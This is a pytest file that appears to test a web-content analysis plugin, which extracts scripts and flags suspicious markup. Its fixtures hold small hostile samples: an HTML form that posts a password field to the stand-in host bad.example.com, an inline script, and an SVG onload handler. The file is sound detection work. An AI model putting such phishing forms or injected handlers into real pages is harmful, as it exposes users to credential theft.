"""The web plugin on a harmless page that uses attackers' tricks. Needs Docker."""

import pytest

from .conftest import Workshop

pytestmark = pytest.mark.isolation


def test_page_keeps_the_contract(workshop: Workshop) -> None:
    data = (
        b"<html><form action='https://bad.example.com/p.php'><input type=password></form>"
        b"<script>go()</script>"
    )
    analysis = workshop.check("web", data, "web/html")
    [child] = analysis.children
    assert child.name == "script-1.js"
    [finding] = analysis.run.findings
    [evidence] = finding.evidence
    assert data[evidence.start :].startswith(b"<form action=")


def test_picture_keeps_the_contract(workshop: Workshop) -> None:
    data = b"<svg xmlns='http://www.w3.org/2000/svg' onload='x()'/>"
    analysis = workshop.check("web", data, "web/svg")
    assert [child.name for child in analysis.children] == ["event-handlers.js"]
